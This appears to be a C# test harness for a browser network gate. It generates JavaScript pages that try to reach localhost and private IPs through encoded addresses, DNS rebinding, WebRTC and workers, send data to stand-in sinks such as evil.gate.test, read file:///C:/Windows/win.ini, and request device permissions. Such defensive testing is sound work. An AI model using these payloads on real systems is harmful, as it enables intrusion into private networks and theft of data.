#if GATE_TEST_SEAM
namespace Sahar.Lab;

/// <summary>home: it must not arrive at the laptop or the home. send: a request that is not GET/HEAD/OPTIONS must not go out.
/// open: a two-way line (WebSocket) to a public site. power: a file, a permission, a program, a window (lock only).
/// dns: the browser's own lookup.</summary>
internal sealed record Trick(string Id, string Kind, string Body, string Headers = "", string Host = "evil.gate.test", int Ms = 2500);

internal static class Tricks
{
    public const string Public = "198.51.100.77";   // the laptop's own public-looking address (the workflow adds it)
    public const string LeakName = "gateprobe-leak.example.com";

    /// <summary>The addresses one by one, each on the ports it could be found at.</summary>
    private static (string Name, string[] Urls)[] Addresses(string own)
    {
        string[] All(string h) => [$"https://{h}/a", $"https://{h}:8443/a", $"http://{h}/a", $"http://{h}:8080/a"];
        return [("127.0.0.1", All("127.0.0.1")), ("localhost", All("localhost")), ("sub.localhost", All("x.localhost")), ("localhost-dot", All("localhost.")),
            ("ipv6-loopback", All("[::1]")), ("ipv6-mapped", All("[::ffff:127.0.0.1]")), ("zero", All("0.0.0.0")), ("decimal", All("2130706433")),
            ("octal", All("0177.0.0.1")), ("hex", All("0x7f.0.0.1")), ("127.1", All("127.1")), ("runner-own", All(own)), ("192.168", All("192.168.77.1")),
            ("10.x", All("10.77.0.1")), ("link-local", All("169.254.77.1")), ("cgnat", All("100.64.77.1")), ("ula-v6", All("[fd77::1]")),
            ("own-public-v4", All(Public)), ("name-to-loopback", All("private.gate.test")), ("name-to-private", All("private10.gate.test")), ("name-to-mixed", All("mixed.gate.test"))];
    }

    private static string Js(string s) => "<!doctype html><title>t</title><body><script>\n" + s + "\n</script>";

    /// <summary>What every page starts with: H = the main home addresses, each() over them, js() a worker's address.</summary>
    private static string Pre(string own) => $$$"""
        const H=['https://127.0.0.1','https://127.0.0.1:8443','http://127.0.0.1:8080','https://localhost','https://[::1]','https://{{{own}}}','https://192.168.77.1','https://10.77.0.1','https://{{{Public}}}','https://private.gate.test'];
        const each=f=>H.forEach((h,i)=>{try{f(h+'/'+Math.random(),i)}catch(e){}});
        const el=(t,a,p)=>{const e=document.createElement(t);Object.assign(e,a);(p||document.body).appendChild(e);return e};
        const js=c=>'/js?c='+encodeURIComponent(c), red=(u,s)=>'/r?s='+(s||302)+'&u='+encodeURIComponent(u);
        const report=x=>{new Image().src='/report?bad='+encodeURIComponent(x)};
        const FH="for(const h of "+JSON.stringify(H)+")fetch(h+'/w',{mode:'no-cors'}).catch(()=>{});";
        const O='https://other.gate.test/sink';
        const PO="fetch('"+O+"?w',{method:'POST',body:'x',mode:'no-cors'}).catch(()=>{});";
        const W='wss://other.gate.test/ws';
        const tag=s=>'<script>'+s+'<'+'/script>';

        """;

    public static List<Trick> List(string own)
    {
        var list = new List<Trick>();
        var pre = Pre(own);
        void Add(string id, string kind, string js, string headers = "", int ms = 2500) => list.Add(new(id, kind, Js(pre + js), headers, Ms: ms));
        foreach (var (name, urls) in Addresses(own))
            Add("addr-" + name, "home", "for(const u of " + System.Text.Json.JsonSerializer.Serialize(urls) + ")fetch(u,{mode:'no-cors'}).catch(()=>{});");

        // Every way a page can ask.
        Add("img", "home", "each(u=>new Image().src=u)");
        Add("xhr", "home", "each(u=>{const x=new XMLHttpRequest();x.open('GET',u);x.send()})");
        Add("iframe", "home", "each(u=>el('iframe',{src:u}))");
        Add("srcdoc-frame", "home", "each(u=>el('iframe',{srcdoc:'<img src=\"'+u+'\">'}))");
        Add("sandbox-frame", "home", "each(u=>{const f=document.createElement('iframe');f.sandbox='allow-scripts';f.srcdoc=tag('fetch(\"'+u+'\",{mode:\"no-cors\"})');document.body.appendChild(f)})");
        Add("blob-frame", "home", "each(u=>el('iframe',{src:URL.createObjectURL(new Blob(['<img src=\"'+u+'\">'],{type:'text/html'}))}))");
        Add("data-frame", "home", "each(u=>el('iframe',{src:'data:text/html,'+encodeURIComponent('<img src=\"'+u+'\">')}))");
        Add("script", "home", "each(u=>el('script',{src:u}))");
        Add("style-font-css", "home", "each((u,i)=>{el('link',{rel:'stylesheet',href:u});el('style',{textContent:'@font-face{font-family:f'+i+';src:url('+u+')}.c'+i+'{font-family:f'+i+';background:url('+u+'b)}'});el('p',{className:'c'+i,textContent:'x'})})");
        Add("media-object", "home", "each(u=>{el('video',{src:u,preload:'auto'}).load();el('audio',{src:u,preload:'auto'});el('object',{data:u});el('embed',{src:u});el('input',{type:'image',src:u})})");
        Add("icon-manifest", "home", "each(u=>{el('link',{rel:'icon',href:u},document.head);el('link',{rel:'manifest',href:u},document.head)})");
        Add("form-get-frame", "home", "each((u,i)=>{el('iframe',{name:'f'+i});const f=el('form',{action:u,method:'get',target:'f'+i});f.submit()})");
        Add("form-get-top", "home", "el('form',{action:'https://127.0.0.1/f',method:'get'}).submit()");
        Add("form-post-frame", "home", "each((u,i)=>{el('iframe',{name:'f'+i});const f=el('form',{action:u,method:'post',target:'f'+i});f.submit()})");
        Add("top-navigation", "home", "location='https://127.0.0.1/top'");
        Add("top-navigation-http", "home", "location='http://127.0.0.1:8080/top'");
        Add("window-open", "home", "each(u=>window.open(u));el('a',{href:'https://127.0.0.1/w',target:'_blank'}).click()");
        Add("beacon", "home", "each(u=>navigator.sendBeacon(u,'x'))");
        Add("keepalive", "home", "each(u=>fetch(u,{mode:'no-cors',keepalive:true}).catch(()=>{}))");
        Add("a-ping", "home", "const a=el('a',{href:'#x'});a.ping=H.join(' ');a.click()");
        Add("worker-blob", "home", "new Worker(URL.createObjectURL(new Blob([FH])))");
        Add("worker-net", "home", "new Worker(js(FH))");
        Add("shared-worker", "home", "new SharedWorker(js(FH))");
        Add("service-worker", "home", "navigator.serviceWorker.register(js(FH),{scope:'/sw1/'})", ms: 4000);
        Add("fresh-realm", "home", "const w=el('iframe',{}).contentWindow;each(u=>{w.fetch(u,{mode:'no-cors'}).catch(()=>{});try{new w.WebSocket(u.replace('http','ws'))}catch(e){}})");
        Add("websocket", "home", "each(u=>new WebSocket(u.replace('http','ws')))");
        Add("worker-websocket", "home", "new Worker(URL.createObjectURL(new Blob(['for(const h of '+JSON.stringify(H)+')try{new WebSocket(h.replace(\"http\",\"ws\")+\"/w\")}catch(e){}'])))");
        Add("eventsource", "home", "each(u=>new EventSource(u))");
        Add("webtransport", "home", "each(u=>{const w=new WebTransport(u.replace('http:','https:').replace(':8443','').replace(':8080',''));w.ready.catch(()=>{});w.closed.catch(()=>{})})", ms: 4000);
        Add("prefetch", "home", "each(u=>{el('link',{rel:'prefetch',href:u},document.head);el('link',{rel:'preload',as:'fetch',href:u},document.head);el('link',{rel:'modulepreload',href:u},document.head);el('link',{rel:'prerender',href:u},document.head)})");
        Add("preconnect", "home", "each(u=>el('link',{rel:'preconnect',href:u},document.head))");
        Add("link-header", "home", "", $"Link: <https://127.0.0.1/>; rel=preconnect, <https://{own}/x>; rel=preload; as=script\r\n");
        Add("speculation", "home", "el('script',{type:'speculationrules',textContent:JSON.stringify({prefetch:[{source:'list',urls:H,eagerness:'immediate'}],prerender:[{source:'list',urls:H,eagerness:'immediate'}]})})");
        Add("redirect-fetch", "home", "each(u=>fetch(red(u),{mode:'no-cors'}).catch(()=>{}))");
        Add("redirect-img-307", "home", "each(u=>new Image().src=red(u,307))");
        Add("redirect-frame", "home", "each(u=>el('iframe',{src:red(u)}))");
        Add("redirect-top", "home", "location=red('https://127.0.0.1/redirected')");
        list.Add(new("meta-refresh", "home", "<!doctype html><meta http-equiv=refresh content='0;url=https://127.0.0.1/meta'>"));
        Add("refresh-header", "home", "", "Refresh: 0; url=https://127.0.0.1/refresh\r\n");
        Add("webrtc", "home", $$$"""
            (async()=>{const ips=['127.0.0.1','{{{own}}}','192.168.77.1','10.77.0.1','{{{Public}}}'];const ice=[];
            for(const ip of ips.slice(0,3)){ice.push({urls:'stun:'+ip+':3478'});ice.push({urls:['turn:'+ip+':443?transport=tcp','turns:'+ip+':443?transport=tcp'],username:'a',credential:'b'})}
            const a=new RTCPeerConnection({iceServers:ice}),b=new RTCPeerConnection();a.createDataChannel('x');
            await a.setLocalDescription(await a.createOffer());await b.setRemoteDescription(a.localDescription);await b.setLocalDescription(await b.createAnswer());await a.setRemoteDescription(b.localDescription);
            for(const ip of ips){await a.addIceCandidate({candidate:'candidate:1 1 udp 2122260223 '+ip+' 3478 typ host',sdpMid:'0'}).catch(()=>{});
            await a.addIceCandidate({candidate:'candidate:2 1 tcp 1518280447 '+ip+' 8080 typ host tcptype passive',sdpMid:'0'}).catch(()=>{})}})()
            """, ms: 7000);
        Add("webrtc-fresh-realm", "home", $$$"""
            const R=el('iframe',{}).contentWindow.RTCPeerConnection;(async()=>{const a=new R({iceServers:[{urls:'stun:{{{own}}}:3478'},{urls:'stun:127.0.0.1:3478'},{urls:'stun:{{{Public}}}:3478'},{urls:'turn:{{{own}}}:443?transport=tcp',username:'a',credential:'b'}]});
            a.createDataChannel('x');await a.setLocalDescription(await a.createOffer())})()
            """, ms: 7000);
        // Its name is public for the page itself and 127.0.0.1 for every later lookup.
        list.Add(new("rebinding", "home", Js(pre + "setTimeout(()=>{for(let i=0;i<4;i++)fetch('https://rebind.gate.test/again?'+i).catch(()=>{})},500)"), Host: "rebind.gate.test"));

        // Anything but reading.
        Add("post-fetch", "send", "fetch(O+'?1',{method:'POST',body:'x'}).catch(()=>{});fetch('/sink',{method:'POST',body:'x',mode:'no-cors'}).catch(()=>{})");
        Add("put-delete-patch", "send", "for(const m of ['PUT','DELETE','PATCH'])fetch('/sink?'+m,{method:m}).catch(()=>{})");
        Add("post-xhr", "send", "const x=new XMLHttpRequest();x.open('POST',O);x.send('x')");
        Add("post-sync-xhr", "send", "const x=new XMLHttpRequest();x.open('POST','/sink',false);x.send('x')");
        Add("post-form-top", "send", "el('form',{action:O,method:'post'}).submit()");
        Add("post-form-frame", "send", "el('iframe',{name:'q'});el('form',{action:'/sink',method:'post',target:'q'}).submit()");
        Add("post-form-blank", "send", "el('form',{action:O,method:'post',target:'_blank'}).submit()");
        Add("post-in-frame", "send", "el('iframe',{src:'/html?b='+encodeURIComponent(tag(PO))})");
        Add("post-in-other-frame", "send", "el('iframe',{src:'https://other.gate.test/html?b='+encodeURIComponent(tag(PO))})");
        Add("post-sandbox-frame", "send", "const f=document.createElement('iframe');f.sandbox='allow-scripts allow-forms';f.src='/html?b='+encodeURIComponent(tag(PO));document.body.appendChild(f)");
        Add("post-fresh-realm", "send", "const w=el('iframe',{}).contentWindow;w.fetch(O,{method:'POST',mode:'no-cors',body:'x'}).catch(()=>{});w.navigator.sendBeacon(O,'x')");
        Add("post-beacon", "send", "navigator.sendBeacon(O,'x');navigator.sendBeacon('/sink','x')");
        Add("post-keepalive", "send", "fetch(O,{method:'POST',mode:'no-cors',keepalive:true,body:'x'}).catch(()=>{})");
        Add("post-unload", "send", "addEventListener('pagehide',()=>{fetch(O,{method:'POST',mode:'no-cors',keepalive:true,body:'x'});navigator.sendBeacon(O,'x')});setTimeout(()=>location='/html?b=x',300)");
        Add("post-fetchlater", "send", "fetchLater(O,{method:'POST',body:'x',activateAfter:0})");
        Add("post-a-ping", "send", "const a=el('a',{href:'#x'});a.ping=O;a.click()");
        Add("post-307", "send", "fetch(red(O,307),{method:'POST',mode:'no-cors',body:'x'}).catch(()=>{})");
        Add("post-worker", "send", "new Worker(URL.createObjectURL(new Blob([PO])));new Worker(js(PO))");
        Add("post-shared-worker", "send", "new SharedWorker(js(PO))");
        Add("post-service-worker", "send", "navigator.serviceWorker.register(js(PO),{scope:'/sw2/'})", ms: 4000);
        Add("csp-report-uri", "send", "new Image().src='https://blocked.example/x'", "Content-Security-Policy: img-src 'self'; report-uri /sink\r\n");
        Add("csp-report-only", "send", "new Image().src='https://other.gate.test/i'", "Content-Security-Policy-Report-Only: img-src 'self'; report-uri /sink\r\n");
        Add("csp-report-to", "send", "new Image().src='https://blocked.example/x'", "Reporting-Endpoints: g=\"https://evil.gate.test/sink\"\r\nContent-Security-Policy: img-src 'self'; report-to g\r\n", ms: 8000);
        Add("nel", "send", "fetch('/nothing').catch(()=>{})",
            "Report-To: {\"group\":\"n\",\"max_age\":600,\"endpoints\":[{\"url\":\"https://evil.gate.test/sink\"}]}\r\nNEL: {\"report_to\":\"n\",\"max_age\":600,\"success_fraction\":1.0,\"failure_fraction\":1.0}\r\n", ms: 8000);

        // A two-way line to a public site: it looks like one GET, then carries anything both ways.
        Add("ws-public", "open", "new WebSocket(W)");
        Add("ws-fresh-realm", "open", "new (el('iframe',{}).contentWindow.WebSocket)(W)");
        Add("ws-srcdoc", "open", "el('iframe',{srcdoc:tag('new WebSocket(\"'+W+'\")')})");
        Add("ws-same-site-frame", "open", "el('iframe',{src:'/html?b='+encodeURIComponent(tag('new WebSocket(\"'+W+'\")'))})");
        Add("ws-other-frame", "open", "el('iframe',{src:'https://other.gate.test/html?b='+encodeURIComponent(tag('new WebSocket(\"'+W+'\")'))})");
        Add("ws-worker", "open", "new Worker(URL.createObjectURL(new Blob(['new WebSocket(\"'+W+'\")'])))");
        Add("ws-shared-worker", "open", "new SharedWorker(js('new WebSocket(\"'+W+'\")'))");
        Add("ws-service-worker", "open", "navigator.serviceWorker.register(js('new WebSocket(\"'+W+'\")'),{scope:'/sw3/'})", ms: 4000);

        Add("dns-prefetch", "dns", $"el('link',{{rel:'dns-prefetch',href:'https://{LeakName}'}},document.head)", ms: 3000);

        // What a page must not be given (it reports back with a GET when it is).
        Add("file-read", "power", "fetch('file:///C:/Windows/win.ini').then(()=>report('file')).catch(()=>{});el('iframe',{src:'file:///C:/Windows/win.ini'});setTimeout(()=>{location='file:///C:/Windows/win.ini'},800)");
        Add("permissions", "power", """
            navigator.mediaDevices?.getUserMedia({audio:true}).then(()=>report('mic')).catch(()=>{});navigator.mediaDevices?.getUserMedia({video:true}).then(()=>report('camera')).catch(()=>{});
            navigator.geolocation?.getCurrentPosition(()=>report('place'),()=>{});globalThis.Notification?.requestPermission().then(x=>{if(x==='granted')report('notify')});
            navigator.clipboard?.readText().then(()=>report('clipboard')).catch(()=>{});navigator.mediaDevices?.getDisplayMedia?.().then(()=>report('screen')).catch(()=>{});
            """);
        Add("program", "power", "el('a',{href:'mailto:a@b.example'}).click();setTimeout(()=>location='ms-settings:about',500);el('iframe',{src:'calculator:'})");
        Add("download", "power", "el('a',{href:'/file',download:'gateprobe.bin'}).click();setTimeout(()=>location='/file',500);el('iframe',{src:'/file'})");
        Add("new-window", "power", "if(window.open('/html?b=x'))report('window')");
        Add("dialogs", "power", "alert(1);if(confirm('x'))report('confirm');print();document.documentElement.requestFullscreen().then(()=>report('full')).catch(()=>{})");
        Add("file-chooser", "power", "const i=el('input',{type:'file'});i.click();globalThis.showOpenFilePicker?.().then(()=>report('picker')).catch(()=>{})");
        return list;
    }

    /// <summary>The last one: the gate stops while the page is open, and the page goes on trying.</summary>
    public static Trick GateGone(string own) => new("gate-gone", "home", Js(Pre(own)
        + "setInterval(()=>{each(u=>{fetch(u,{mode:'no-cors'}).catch(()=>{});new Image().src=u});el('iframe',{src:'https://127.0.0.1/gone'})},1500)"));
}
#endif
